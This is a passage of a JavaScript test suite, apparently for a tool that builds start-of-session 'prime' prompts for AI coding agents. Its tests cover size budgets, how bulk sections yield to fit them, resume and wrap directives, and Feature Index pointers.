          fs.rmSync(path.join(ownDir, 'fixture-contract.md'), { force: true });
        }
      });

      it('#557: contract body is omitted (with a pointer) when the budget cannot hold a useful fragment', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\n' + 'line\n'.repeat(200));
        process.env.MEDUSA_CONTRACT_PATH = contractFile;

        const lines = sessions._medusaContractSection(100);
        const section = lines.join('\n');
        assert.ok(section.includes('Omitted to fit the prime size budget'), 'omission is announced');
        assert.ok(section.includes(contractFile), 'the pointer names the source doc');
        assert.equal(section.includes('line\nline'), false, 'no contract body ships');
      });

      it('#557: the contract is trimmed with an honest note when the budget holds a useful fragment but not the whole text', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        fs.writeFileSync(contractFile, '# Fixture Consumer Contract\n' + 'line\n'.repeat(200));
        process.env.MEDUSA_CONTRACT_PATH = contractFile;

        const section = sessions._medusaContractSection(1000).join('\n');
        assert.ok(section.includes('truncated to fit the prime size budget'), 'the trim is announced honestly');
        assert.ok(section.includes(contractFile), 'the trim note names the source doc');
        assert.equal(section.includes('Omitted to fit the prime size budget'), false, 'a budget this size must trim, not omit');
      });

      it('#557: the full contract still embeds when no cap constrains it', () => {
        const contractFile = path.join(projDir, 'fixture-contract.md');
        const body = '# Fixture Consumer Contract\n' + 'protocol detail line\n'.repeat(50);
        fs.writeFileSync(contractFile, body);
        process.env.MEDUSA_CONTRACT_PATH = contractFile;

        const section = sessions._medusaContractSection(Infinity).join('\n');
        assert.ok(section.includes(body.trim()), 'the whole contract embeds under an infinite budget');
        assert.equal(section.includes('truncated'), false, 'no trim note when nothing was trimmed');
      });
    });

    describe('startup channel budget (#749)', () => {
      it('uses the budget the engine declares', () => {
        // Synthetic profiles on purpose: asserting that OUR json says 10000
        // would compare this repo against this repo and could never detect the
        // upstream limit changing. What is testable here is that a declared
        // budget is honored — the number's provenance is documented at the
        // resolver and must be re-verified at its source.
        assert.equal(
          sessions._resolvePrimeBudget({ capabilities: { startupInjection: { maxChars: 1234 } } }),
          1234
        );
      });

      it('falls back to the historical budget when an engine declares nothing', () => {
        const fallback = sessions.PRIME_MAX_TOKENS * 4;
        assert.equal(sessions._resolvePrimeBudget(null), fallback,
          'a null profile must not zero the budget');
        assert.equal(sessions._resolvePrimeBudget({}), fallback);
        assert.equal(sessions._resolvePrimeBudget({ capabilities: {} }), fallback,
          'an engine that declares no channel keeps its previous behavior');
      });

      it('rejects a malformed declaration, and says so rather than falling back quietly', () => {
        const fallback = sessions.PRIME_MAX_TOKENS * 4;
        const { setLevel: setLogLevel } = require('../lib/logger');
        const warnings = [];
        // The logger sends everything below `error` to stdout, not stderr.
        const originalWrite = process.stdout.write.bind(process.stdout);
        setLogLevel('warn');
        process.stdout.write = (chunk, ...rest) => { warnings.push(String(chunk)); return originalWrite(chunk, ...rest); };
        try {
          // A zero or negative budget would empty every prime; a string makes
          // the length comparison meaningless. All fall back — but an operator
          // who typo'd the value must not be left believing a limit is in force.
          for (const bad of [0, -5, '10000']) {
            assert.equal(
              sessions._resolvePrimeBudget({ id: 'fixture', capabilities: { startupInjection: { maxChars: bad } } }),
              fallback, `${JSON.stringify(bad)} is not a budget`);
          }
        } finally {
          process.stdout.write = originalWrite;
          setLogLevel('error');
        }
        const unusable = warnings.filter((w) => w.includes('unusable startupInjection.maxChars'));
        assert.equal(unusable.length, 3,
          'each malformed declaration is reported, not silently swallowed');
      });

      it('no blind tail slice remains in the prime assembler', () => {
        // Structural guard. The slice was the mechanism that silently removed
        // the wrap directive in production; behavior tests prove it is
        // not reached today, this proves it cannot be reintroduced quietly.
        const src = fs.readFileSync(require.resolve('../lib/sessions.js'), 'utf8');
        assert.equal(src.includes('[Prime prompt truncated]'), false,
          'sessions.js must not carry a blind-truncation marker');
      });
    });

    it('does not inject methodology heading or description (#102 — already in CLAUDE.md + pill)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('## Methodology:'), false, 'prime should not carry methodology heading');
      assert.equal(prompt.includes('## Current Phase:'), false, 'prime should not carry current phase heading');
    });

    it('includes active learnings', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      store.learnings.create({
        projectId: project.id,
        content: 'Always validate inputs',
        tier: 'active'
      });

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.ok(prompt.includes('Always validate inputs'));
      assert.ok(prompt.includes('Active Learnings'));
    });

    it('does not inject Shared Infrastructure pointer for single group (#102 — docs already in CLAUDE.md)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const group = store.projectGroups.create({ name: 'shared-infra', description: 'shared infra' });
      store.projectGroups.addMember(group.id, project.id);
      store.sharedDocs.create({
        groupId: group.id,
        name: 'NETWORK',
        filePath: '/tmp/NETWORK.md',
        injectIntoConfig: true,
        injectMode: 'reference'
      });

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('Shared Infrastructure'), false, 'prime should not surface Shared Infrastructure heading');
      assert.equal(prompt.includes('1 shared doc linked'), false, 'prime should not surface shared-doc counts');

      store.projectGroups.delete(group.id);
    });

    it('does not inject sharedDir path (#102)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const group = store.projectGroups.create({ name: 'frontend libs', sharedDir: '/tmp/shared-frontend' });
      store.projectGroups.addMember(group.id, project.id);
      store.sharedDocs.create({
        groupId: group.id,
        name: 'STYLES',
        filePath: '/tmp/shared-frontend/STYLES.md',
        injectIntoConfig: true,
        injectMode: 'reference'
      });

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('/tmp/shared-frontend'), false, 'prime should not echo sharedDir paths');

      store.projectGroups.delete(group.id);
    });

    it('does not list multiple groups in bulleted format (#102)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const g1 = store.projectGroups.create({ name: 'group-alpha' });
      const g2 = store.projectGroups.create({ name: 'group-beta' });
      store.projectGroups.addMember(g1.id, project.id);
      store.projectGroups.addMember(g2.id, project.id);
      store.sharedDocs.create({ groupId: g1.id, name: 'DOC1', filePath: '/tmp/d1.md', injectIntoConfig: true, injectMode: 'reference' });
      store.sharedDocs.create({ groupId: g2.id, name: 'DOC2', filePath: '/tmp/d2.md', injectIntoConfig: true, injectMode: 'reference' });
      store.sharedDocs.create({ groupId: g2.id, name: 'DOC3', filePath: '/tmp/d3.md', injectIntoConfig: true, injectMode: 'reference' });

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('Shared Infrastructure'), false);
      assert.equal(prompt.includes('group-alpha'), false);
      assert.equal(prompt.includes('group-beta'), false);

      store.projectGroups.delete(g1.id);
      store.projectGroups.delete(g2.id);
    });

    it('omits shared infrastructure when project has no groups with docs', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.ok(!prompt.includes('Shared Infrastructure'));
    });

    it('includes last session summary', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      // Create and wrap a session in the store
      const session = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'prime-wrap-test'
      });
      store.sessions.wrap(session.id, 'Completed chunk 4 with 108 tests');

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.ok(prompt.includes('Last Session Summary'));
      assert.ok(prompt.includes('Completed chunk 4'));
    });

    it('omits playbook AND methodology heading (#102 — both belong in CLAUDE.md, not prime)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.ok(!prompt.includes('Session Playbook'), 'playbook should not be in prime prompt');
      assert.ok(!prompt.includes('Janitor Pass'), 'playbook details should not be in prime prompt');
      assert.equal(prompt.includes('Methodology: Prawduct'), false, 'methodology heading should not be in prime (#102)');
    });

    it('does not inject Active Extension Rules with definitions (#102 — already in CLAUDE.md)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const projConfig = store.projectConfig.load(project.path);
      projConfig.rules = projConfig.rules || { extensions: {} };
      projConfig.rules.extensions.independentCritic = true;
      projConfig.rules.extensions.docsParity = true;
      store.projectConfig.save(project.path, projConfig);

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('## Active Extension Rules'), false, 'no Active Extension Rules heading');
      assert.equal(prompt.includes('**independentCritic**:'), false, 'no rule definitions');
      assert.equal(prompt.includes('**docsParity**:'), false, 'no rule definitions');
    });

    it('does not list plain rule names either (#102 — extension rules block fully removed)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const projConfig = store.projectConfig.load(project.path);
      projConfig.rules = projConfig.rules || { extensions: {} };
      projConfig.rules.extensions.customRule = true;
      store.projectConfig.save(project.path, projConfig);

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('## Active Extension Rules'), false, 'no Active Extension Rules heading');
      assert.equal(prompt.includes('- customRule'), false, 'no rule list');

      delete projConfig.rules.extensions.customRule;
      store.projectConfig.save(project.path, projConfig);
    });

    it('does not inject Previous Methodology Archives (#102 — AI can find filesystem itself)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const projConfig = store.projectConfig.load(project.path);
      projConfig.methodologyArchives = [
        { archivePath: '.tangleclaw/project.json.archived/2025-12-01' }
      ];
      store.projectConfig.save(project.path, projConfig);

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('## Previous Methodology Archives'), false);
      assert.equal(prompt.includes('archived'), false, 'no archive pointer text');

      delete projConfig.methodologyArchives;
      store.projectConfig.save(project.path, projConfig);
    });

    it('prime carries header + branding flourish on a clean project (no learnings, no last session, no audit mode)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.match(prompt, /^# Session Start — prime-test/m, 'header present');
      assert.match(prompt, /\*TangleClaw'd into existence\.\*/, 'branding flourish present');
    });

    it('carries the unconditional banner-emit instruction in the header block (fires for every session/model, no continuity index needed)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);
      // The instruction must appear even on a clean project with no continuity
      // index (i.e. outside the Resume branch) — this is the whole point of the
      // hoist: the legacy-summary / no-index path used to drop the banner.
      assert.match(prompt, /begin your FIRST visible reply/i, 'unconditional emit instruction present');
      assert.ok(prompt.includes('whatever the model'), 'declared engine/model-agnostic');
      assert.ok(
        prompt.includes('does NOT authorize starting work'),
        'visible-output requirement is split from any wait-for-confirmation directive'
      );
      // The instruction must precede the branding line it refers to being echoed,
      // and sit in the header block before session-ownership content.
      const emitIdx = prompt.indexOf('begin your FIRST visible reply');
      const ownershipIdx = prompt.indexOf('Session Ownership');
      assert.ok(emitIdx > -1, 'emit instruction found');
      if (ownershipIdx > -1) {
        assert.ok(emitIdx < ownershipIdx, 'emit instruction sits in the header block, before ownership');
      }
    });

    it('does not inject Project Version Recording protocol (#101 — TC owns the writer)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');
      const prompt = sessions.generatePrimePrompt(project, engine);

      assert.equal(prompt.includes('## Project Version Recording'), false, 'prime should not include version-recording heading');
      assert.equal(prompt.includes('.tangleclaw/project-version.txt'), false, 'prime should not reference cache file path');
      assert.equal(prompt.includes('git describe'), false, 'prime should not mention git tags as a fallback');
      assert.equal(prompt.includes('recorded_at:'), false, 'prime should not show cache file format');
    });

    it('omits version recording for all methodologies (#101)', () => {
      const project = store.projects.getByName('prime-test');
      const engine = store.engines.get('claude');

      const prompt = sessions.generatePrimePrompt(project, engine);
      assert.equal(prompt.includes('## Project Version Recording'), false, 'prime should not include version recording');
    });

    describe('Resume directive (CC-1 — READ half of the Continuity Contract)', () => {
      const continuity = require('../lib/continuity');
      let resumeProject;

      before(() => {
        const projDir = path.join(projectsDir, 'resume-test');
        fs.mkdirSync(projDir, { recursive: true });
        resumeProject = store.projects.create({
          name: 'resume-test',
          path: projDir,
          engine: 'claude'
        });
      });

      afterEach(() => {
        // Tear down the index so each case starts from a known state.
        fs.rmSync(continuity.storeDir(resumeProject.path), { recursive: true, force: true });
      });

      it('upgrades to an actionable visible-resume directive when an index exists', () => {
        const engine = store.engines.get('claude');
        continuity.writeIndex(resumeProject.path, {
          project: 'resume-test',
          currentState: 'CC-1 spine landed; tests green.',
          nextAction: 'stopped at CC-1 · next is CC-2 · open continuity-contract.md',
          freshness: { sha: 'abc1234', branch: 'feat/cc-1', writtenAt: '2026-06-15' }
        });

        const prompt = sessions.generatePrimePrompt(resumeProject, engine);
        assert.match(prompt, /## Resume — the proposal that closes your initialization/);
        assert.ok(prompt.includes('hidden context'), 'explains the prime is hidden');
        assert.ok(prompt.includes('Freshness check FIRST'), 'mandates a freshness check');
        assert.ok(prompt.includes('We left off at'), 'gives the visible resume wording');
        assert.ok(prompt.includes("TangleClaw'd into existence"), 're-emits the banner visibly');
        // The unconditional header-block instruction is present here too — proving
        // the banner-emit directive is truly branch-independent (Resume path).
        assert.match(prompt, /begin your FIRST visible reply/i, 'unconditional banner-emit instruction present in the Resume path');
        assert.ok(prompt.includes('Wait for the operator'), 'confirm-before-fire, no auto-execute');
        // Surfaces the recorded fields + freshness stamp.
        assert.ok(prompt.includes('next is CC-2'));
        assert.ok(prompt.includes('CC-1 spine landed'));
        assert.ok(prompt.includes('abc1234'));
        // The passive legacy heading is replaced, not duplicated.
        assert.equal(prompt.includes('## Last Session Summary'), false);
      });

      it('surfaces a degraded wrap tier in the resume stamp (CC-7)', () => {
        const engine = store.engines.get('claude');
        continuity.writeIndex(resumeProject.path, {
          project: 'resume-test',
          currentState: 'captured, but no reflection fold.',
          nextAction: 'next is X',
          freshness: { sha: 'abc1234', branch: 'main', writtenAt: '2026-06-15', tier: 'no-plugin' }
        });
        const prompt = sessions.generatePrimePrompt(resumeProject, engine);
        assert.match(prompt, /Wrap tier: no-plugin \(judgment may be thin — verify\)/);
      });

      it('omits the tier line for a full-tier wrap (no noise)', () => {
        const engine = store.engines.get('claude');
        continuity.writeIndex(resumeProject.path, {
          project: 'resume-test',
          currentState: 'all captured.',
          nextAction: 'next is Y',
          freshness: { sha: 'abc1234', branch: 'main', writtenAt: '2026-06-15', tier: 'full' }
        });
        const prompt = sessions.generatePrimePrompt(resumeProject, engine);
        assert.equal(prompt.includes('Wrap tier:'), false);
      });

      it('falls back to the passive Last Session Summary when no index exists', () => {
        const engine = store.engines.get('claude');
        const session = store.sessions.start({
          projectId: resumeProject.id, engineId: 'claude', tmuxSession: 'resume-wrap'
        });
        store.sessions.wrap(session.id, 'Legacy passive summary blob');

        const prompt = sessions.generatePrimePrompt(resumeProject, engine);
        assert.ok(prompt.includes('## Last Session Summary'));
        assert.ok(prompt.includes('Legacy passive summary blob'));
        assert.equal(prompt.includes('## Resume'), false);
        // Regression: the legacy (no-index) path took the `else` branch, which
        // previously carried NO banner-emit instruction — so the banner was
        // dropped 100% of the time after a mechanical-only wrap. The hoisted
        // header instruction must still be present here.
        assert.match(prompt, /begin your FIRST visible reply/i, 'unconditional banner-emit instruction survives the legacy path');
        assert.match(prompt, /\*TangleClaw'd into existence\.\*/, 'branding flourish present on the legacy path');
      });

      it('does not offer a resume from a degraded, judgment-empty index', () => {
        const engine = store.engines.get('claude');
        // Mechanical-floor wrap: only a freshness stamp, no captured judgment.
        continuity.writeIndex(resumeProject.path, {
          freshness: { sha: 'x', branch: 'main', writtenAt: '2026-06-15' }
        });
        const prompt = sessions.generatePrimePrompt(resumeProject, engine);
        assert.equal(prompt.includes('## Resume'), false);
      });
    });

    describe('Feature Index injection (#207, chunk 2)', () => {
      // Use a dedicated project to keep config + FEATURES.md state isolated
      // from the other generatePrimePrompt tests above.
      let fiProject;
      let fiProjectPath;
      let featuresPath;

      before(() => {
        fiProjectPath = path.join(projectsDir, 'fi-prime-test');
        fs.mkdirSync(fiProjectPath, { recursive: true });
        store.projects.create({
          name: 'fi-prime-test',
          path: fiProjectPath,
          engine: 'claude'
        });
        fiProject = store.projects.getByName('fi-prime-test');
        featuresPath = path.join(fiProjectPath, 'FEATURES.md');
      });

      beforeEach(() => {
        // Reset project config + filesystem between cases so each test starts
        // from a known state. Default: both gates off, no FEATURES.md.
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: false,
          featureIndexEnabled: false
        });
        try { fs.rmSync(featuresPath, { force: true }); } catch {}
      });

      // The index is REFERENCED, not inlined. Inlining made the prime's length a
      // function of how much had been authored, and the overflow silently ate
      // whatever directive sorted after it. These three tests previously
      // asserted the inlining contract; they now assert the pointer contract
      // that replaced it.
      it('points at FEATURES.md rather than inlining it when all three gates are true', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath, '# Feature Index\n\n## UI / Web\n- **Pill** — lib/pill.js:42\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.ok(prompt.includes('## Feature Index'), 'prime should contain the Feature Index heading');
        assert.ok(prompt.includes('`FEATURES.md`'), 'the pointer names the file to read');
        assert.equal(prompt.includes('**Pill**'), false, 'authored entries must not be inlined');
        assert.equal(prompt.includes('lib/pill.js:42'), false, 'entry file pointers must not be inlined');
      });

      it('census counts curated entries and names the ungraduated backlog', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath,
          '# Feature Index\n\n## Server / API\n\n- **Handler** — serves X. `lib/h.js`\n\n'
          + '## TODO (auto-stubbed 2026-07-02)\n\n'
          + '- **TBD** — touched in this session: `lib/a.js`. <!-- describe -->\n'
          + '- **TBD** — touched in this session: `lib/b.js`. <!-- describe -->\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.ok(prompt.includes('## Feature Index'), 'section header present');
        assert.ok(prompt.includes('1 curated entry'), 'census counts the curated entries');
        assert.ok(prompt.includes('2 auto-stubbed awaiting graduation'), 'census names the backlog');
        // Neither curated bodies nor backlog stubs reach the prime any more —
        // that is the whole point of the demotion.
        assert.equal(prompt.includes('**Handler**'), false, 'curated bodies must not be inlined');
        assert.equal(prompt.includes('**TBD**'), false, 'TBD stubs must not reach the prime');
        assert.equal(prompt.includes('lib/a.js'), false, 'backlog paths must not reach the prime');
      });

      it('the 14-day auto-stub clock (#1196) reaches the generated prime verbatim, not just the entry count', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        const fixture = '# Feature Index\n\n## Server / API\n\n- **Handler** — serves X. `lib/h.js`\n\n'
          + '## TODO (auto-stubbed 2026-07-02)\n\n'
          + '- **TBD** — touched in this session: `lib/a.js`. <!-- describe -->\n'
          + '- **TBD** — touched in this session: `lib/b.js`. <!-- describe -->\n';
        fs.writeFileSync(featuresPath, fixture);

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        // Computed independently from the same two exported functions this
        // suite pins against `lib/feature-index-prime.js`'s own unit tests —
        // this proves `lib/sessions.js` actually CALLS them and surfaces
        // their result verbatim, rather than reimplementing or dropping it.
        const expectedClock = formatStubClock(censusFeatureIndex(fixture));
        assert.ok(expectedClock, 'the fixture has a parseable auto-stub date, so a clock must be computable');
        assert.ok(prompt.includes(expectedClock),
          `prime must carry the exact formatted stub clock (got: ${JSON.stringify(prompt)})`);
        assert.ok(prompt.includes('oldest 2026-07-02'), 'names the oldest auto-stub block\'s date');
        assert.match(prompt, /-?\d+ days? before the 14-day index guard fails|overdue by \d+ days? \(14-day index guard\)/,
          'names the days remaining (or overdue) before the 14-day guard');
      });

      it('emits no pointer for a seeded stub with nothing in it yet', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        // The shape `_seedFeatureIndexFile` writes on toggle-on: headings and
        // guidance, zero entries. Pointing an agent at this says "read this
        // first" about a file with nothing to read.
        fs.writeFileSync(featuresPath,
          '# Feature Index\n\n<!-- Maintained automatically. -->\n\n## UI / Web\n\n## Server / API\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.equal(prompt.includes('## Feature Index'), false,
          'an index with no entries produces no section at all');
        assert.equal(prompt.includes('0 curated'), false,
          'and certainly never instructs the agent to go read zero entries');
      });

      it('pluralizes the census for a single curated entry', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath,
          '# Feature Index\n\n## Server / API\n\n- **Only** — one thing. `lib/o.js`\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);
        assert.ok(prompt.includes('1 curated entry.'), 'singular entry, and no backlog clause');
        assert.equal(prompt.includes('awaiting graduation'), false,
          'the backlog clause is omitted when there is no backlog');
      });

      it('is skipped when featureIndexEnabled is false (even with silentPrime + capability)', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: false
        });
        fs.writeFileSync(featuresPath, '# Feature Index\n\n- entry\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.equal(prompt.includes('## Feature Index'), false);
      });

      it('is skipped when silentPrime is false (symmetric gate — #125 ADR 0001)', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: false,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath, '# Feature Index\n\n- entry\n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.equal(prompt.includes('## Feature Index'), false,
          'silentPrime=false must short-circuit even when the project toggle is on');
      });

      it('is skipped when the engine lacks supportsSilentPrime capability', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath, '# Feature Index\n\n- entry\n');

        // Synthesize an engine profile that declares no silent-prime support.
        const engineWithoutCapability = {
          id: 'no-silent',
          capabilities: { supportsSilentPrime: false }
        };

        const prompt = sessions.generatePrimePrompt(fiProject, engineWithoutCapability);
        assert.equal(prompt.includes('## Feature Index'), false,
          'engine capability gate must short-circuit injection');
      });

      it('is skipped when engineProfile.capabilities is missing entirely (defensive gate)', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath, '# Feature Index\n\n- entry\n');

        const prompt = sessions.generatePrimePrompt(fiProject, { id: 'no-caps' });
        assert.equal(prompt.includes('## Feature Index'), false);
      });

      it('is skipped gracefully when FEATURES.md is missing (no throw, no section)', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        // FEATURES.md intentionally absent (beforeEach removed it).
        assert.equal(fs.existsSync(featuresPath), false, 'precondition: file absent');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.equal(prompt.includes('## Feature Index'), false,
          'missing FEATURES.md must skip silently — not throw and not insert an empty section');
      });

      it('is skipped when FEATURES.md is whitespace-only (no empty section in prime)', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });
        fs.writeFileSync(featuresPath, '   \n\n\t  \n');

        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        assert.equal(prompt.includes('## Feature Index'), false,
          'whitespace-only FEATURES.md should not produce an empty section');
      });

      it('keeps every directive when FEATURES.md pushes the prompt over budget', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: true
        });

        // A FEATURES.md large enough to exceed the prime's size budget on its
        // own. Bulk reference material must yield to the directives; the
        // directives must never yield to it.
        const huge = '# Feature Index\n\n' + ('- entry padding word '.repeat(2000)) + '\n';
        fs.writeFileSync(featuresPath, huge);
        const engine = store.engines.get('claude');
        const prompt = sessions.generatePrimePrompt(fiProject, engine);

        // Hard precondition: if the budget is ever removed this test must fail
        // loudly, not pass silently against an unbounded prompt.
        assert.ok(Number.isFinite(sessions.PRIME_MAX_TOKENS) && sessions.PRIME_MAX_TOKENS > 0,
          'precondition: the prime size budget is a real number');

        // The load-bearing assertion. Measuring only that the prompt got SHORT
        // ENOUGH treats truncation itself as success — which is how an oversized
        // Feature Index silently ate the wrap directive in production
        // while this test stayed green. What matters is what SURVIVED.
        assert.ok(prompt.includes('## Wrapping this session'),
          'the wrap instructions survive a Feature Index that overflows the budget');
        assert.ok(prompt.includes(WRAP_DIRECTIVE_TAIL),
          'the wrap directive survives a Feature Index that overflows the budget');

        // A blind tail slice is never an acceptable way to meet the budget: its
        // failure mode is a prime the reader cannot tell is incomplete.
        assert.equal(prompt.includes('[Prime prompt truncated]'), false,
          'the budget is met by yielding bulk sections, not by slicing the tail');

        // The declared budget, not the fallback: this project is on the silent
        // -prime path, so the engine's 10,000 is what actually constrains it.
        const declared = sessions._resolvePrimeBudget(engine, { viaStartupHook: true });
        assert.ok(prompt.length <= declared,
          `prompt length ${prompt.length} must fit the declared budget ${declared}`);
      });

      it('bulk sections yield to a tight budget, and say so, while directives stay whole', () => {
        store.projectConfig.save(fiProjectPath, {
          engine: 'claude',
          silentPrime: true,
          featureIndexEnabled: false
        });
        store.learnings.create({
          projectId: fiProject.id,
          content: 'padding learning '.repeat(60),
          tier: 'active'
        });
        const base = store.engines.get('claude');
        // A budget deliberately too small for the learnings block but large
        // enough for the directives, so the yield is the only way to fit.
        // (2400, was 1800: the #1122 ecosystem primer joined every prime, and
        // its yield pointer is part of the non-yielding floor this scenario
        // must accommodate. 3000, was 2400: the #796 "Rule sources in force"
        // directive joined the floor — ~500 chars that never yield. 3100, was
        // 3000: the no-rules source line says what was true at launch and where
        // a later rules block would be (#2317), 83 more chars that never yield.
        // 3310, was 3100: the #1889 chunk-boundary role projection joined every
        // prime, same tier as Active Learnings — even fully yielded, its own
        // pointer is ~200 more chars that are always present by the time this
        // scenario checks whether Active Learnings yielded. 3743, was 3310:
        // the #2888 operating primer (lib/primer-launch-wiring.js#
        // primerForLaunch) joined every prime too, yieldable at the SAME
        // early tier (priority 0) as the ecosystem primer and the
        // chunk-boundary protocol above -- measured against this suite's
        // own fiProject fixture (which carries more accumulated state by
        // this point than an isolated repro shows), its own pointer is 433
        // more chars in the non-yielding floor once it, too, has yielded.
        const TIGHT_BUDGET = 3743;
        const tight = {
          ...base,
          capabilities: { ...base.capabilities, startupInjection: { maxChars: TIGHT_BUDGET } }
        };
        const prompt = sessions.generatePrimePrompt(fiProject, tight);

        assert.equal(prompt.includes('padding learning padding learning'), false,
          'the bulk learning body yields');
        assert.ok(prompt.includes('omitted here to fit the prime size budget'),
          'the omission is announced, not silent');
        assert.ok(prompt.includes('## Active Learnings'),
          'the heading stays so the reader knows something was dropped');
        assert.ok(prompt.includes(WRAP_DIRECTIVE_TAIL),
          'directives are never what yields');
        assert.equal(prompt.includes('[Prime prompt truncated]'), false,
          'yielding replaces slicing entirely');
        // The point of yielding is to MEET the budget. Without this the test
        // would pass on a prime that yielded and still overflowed.
        assert.ok(prompt.length <= TIGHT_BUDGET,
          `yielding must bring the prime within budget (got ${prompt.length})`);
      });

      it('fits the prime to the hook budget minus reserveChars, so a line added afterwards still fits', () => {
        const base = store.engines.get('claude');
        const resPath = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-reserve-'));
        store.projects.create({ name: 'reserve-test', path: resPath });
        store.projectConfig.save(resPath, { engine: 'claude', silentPrime: true });
        const resProject = store.projects.getByName('reserve-test');
        const bare = sessions.generatePrimePrompt(resProject, base);
        // A budget the unreserved prime fills exactly, so any reserve forces a yield.
        const exact = { ...base, capabilities: { ...base.capabilities, startupInjection: { maxChars: bare.length } } };
        assert.equal(sessions.generatePrimePrompt(resProject, exact), bare, 'precondition: it fits with nothing reserved');
        const reserved = sessions.generatePrimePrompt(resProject, exact, { reserveChars: 80 });
        assert.ok(reserved.length + 80 <= bare.length,
          `the prime plus the reserve must fit the budget (got ${reserved.length} + 80 > ${bare.length})`);
      });

      it('warns that directives are filling the channel BEFORE anything is dropped', () => {
        const { setLevel: setLogLevel } = require('../lib/logger');
        const base = store.engines.get('claude');
        // A DEDICATED project: sibling tests seed learnings on the shared
        // fixture, and the advisory measures the non-yielding core. Sizing a
        // budget against a prompt that carries yieldable content makes this
        // test depend on which of its siblings ran first.
        const advPath = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-advisory-'));
        store.projects.create({ name: 'advisory-test', path: advPath });
        store.projectConfig.save(advPath, { engine: 'claude', silentPrime: true });
        const advProject = store.projects.getByName('advisory-test');

        // The advisory measures the CORE — the render with every yieldable
        // section replaced by its pointer. A budget one char under `bare`
        // (the prior probe here) only forces enough yielding to clear that
        // one character, not every yieldable section — correct once there was
        // exactly one (#1122's ecosystem primer) but not once a second
        // (#1889's chunk-boundary projection) joined it. Same two-step
        // derivation `the Medusa contract yields before this project's own
        // bulk does` already uses: an impossible budget (1) forces
        // everything down to its pointer and then APPENDS the overflow
        // report (so its own length overshoots the true floor); a second
        // render AT exactly that length has no overflow to report, which
        // converges on the floor itself.
